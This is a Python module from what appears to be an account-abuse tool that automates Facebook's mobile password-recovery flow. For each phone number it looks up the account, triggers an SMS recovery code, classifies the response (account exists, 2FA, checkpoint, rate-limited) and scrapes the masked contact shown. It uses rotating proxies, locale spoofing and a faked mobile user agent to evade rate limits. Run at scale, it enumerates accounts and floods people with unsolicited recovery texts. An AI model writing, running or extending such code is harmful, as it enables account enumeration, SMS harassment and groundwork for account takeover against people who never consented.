"""The trigger-only chain: identify, then initiate. Two requests, no browser."""

from __future__ import annotations

import re
from dataclasses import dataclass

import httpx

from peradox.engine.geo import GeoProfile
from peradox.engine.pool import Session

UA = (
    "Mozilla/5.0 (Linux; Android 14; SM-A536B) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/126.0.0.0 Mobile Safari/537.36"
)

IDENTIFY = "https://m.facebook.com/login/identify/"
INITIATE = "https://m.facebook.com/ajax/recover/initiate/"

_ARS_JSON = re.compile(r'"ars"\s*:\s*"(\d+)"')
_ARS_HTML = re.compile(r'name="ars"\s+value="(\d+)"')
_NO_ACCOUNT = re.compile(
    r"couldn't find your account|could not find your account|no account found|"
    r"not find your account|no search results",
)
_CONFIRMED = re.compile(r"sent a code|we sent|enter the code")
_MASKED = re.compile(r"(\+\d[\d\s\u2022*]{5,}\d|[\w.+-]+@[\w.-]+\.[a-z]{2,})", re.I)

RETRYABLE = frozenset({"RATE_LIMITED", "PROXY_FAIL"})
TERMINAL = frozenset({"NO_ACCOUNT", "CHECKPOINT", "2FA"})


@dataclass(frozen=True)
class Outcome:
    state: str
    masked: str | None = None


def parse_ars(body: str) -> str | None:
    """`ars` lives in JSON when __a=1, in HTML otherwise. Accept both."""
    body = body.removeprefix("for (;;);")
    match = _ARS_JSON.search(body) or _ARS_HTML.search(body)
    return match.group(1) if match else None


def mask(body: str) -> str | None:
    """Pull the masked contact out of the confirmation sentence only."""
    lowered = body.lower()
    anchor = -1
    for marker in ("sent a code", "we sent", "enter the code"):
        found = lowered.find(marker)
        if found != -1:
            anchor = found
            break
    window = body[anchor:anchor + 240] if anchor >= 0 else body[:400]
    match = _MASKED.search(window)
    return match.group(1).strip() if match else None


def classify(status: int, body: str, location: str | None) -> Outcome:
    """Ordered, because every recovery page contains the word 'code'."""
    lowered = body.removeprefix("for (;;);").lower()
    if status == 429 or "temporarily blocked" in lowered or "please try again later" in lowered:
        return Outcome("RATE_LIMITED")
    if "checkpoint" in (location or "") or "confirm your identity" in lowered:
        return Outcome("CHECKPOINT")
    if "authenticator" in lowered or "two-factor" in lowered or "two factor" in lowered:
        return Outcome("2FA")
    if _CONFIRMED.search(lowered):
        return Outcome("OK_SMS", mask(body))
    if _NO_ACCOUNT.search(lowered):
        return Outcome("NO_ACCOUNT")
    return Outcome("UNKNOWN")


class Trigger:
    """Executes the two-request chain through one session."""

    def __init__(self, timeout: float) -> None:
        self.timeout = timeout

    async def run(self, session: Session, number: str, geo: GeoProfile) -> Outcome:
        await session.bucket.take()
        headers = {
            "Accept-Language": geo.accept_lang,
            "User-Agent": UA,
            "X-Requested-With": "XMLHttpRequest",
            "Accept": "*/*",
        }
        try:
            async with httpx.AsyncClient(
                proxy=session.proxy_url,
                follow_redirects=False,
                timeout=self.timeout,
                headers=headers,
            ) as client:
                client.cookies.set("locale", geo.locale)
                first = await client.post(
                    f"{IDENTIFY}?ctx=recover&locale={geo.locale}",
                    data={"ctx": "recover", "email": number, "did_submit": "Search"},
                )
                ars = parse_ars(first.text)
                if ars is None:
                    if _NO_ACCOUNT.search(first.text.lower()):
                        return Outcome("NO_ACCOUNT")
                    if first.status_code == 429:
                        return Outcome("RATE_LIMITED")
                    if "checkpoint" in (first.headers.get("location") or ""):
                        return Outcome("CHECKPOINT")
                    return Outcome("CHECKPOINT")

                second = await client.post(
                    f"{INITIATE}?ars={ars}&rm=sms&spc=0&fl=default_recover&wsr=0&__a=1",
                    data={"recover_method": "sms", "rm": "sms", "ars": ars},
                )
                return classify(
                    second.status_code,
                    second.text,
                    second.headers.get("location"),
                )
        except (httpx.ProxyError, httpx.ConnectError, httpx.ConnectTimeout) as exc:
            return Outcome("PROXY_FAIL")
        except (httpx.ReadTimeout, httpx.RemoteProtocolError):
            return Outcome("PROXY_FAIL")
        except httpx.HTTPError:
            return Outcome("UNKNOWN")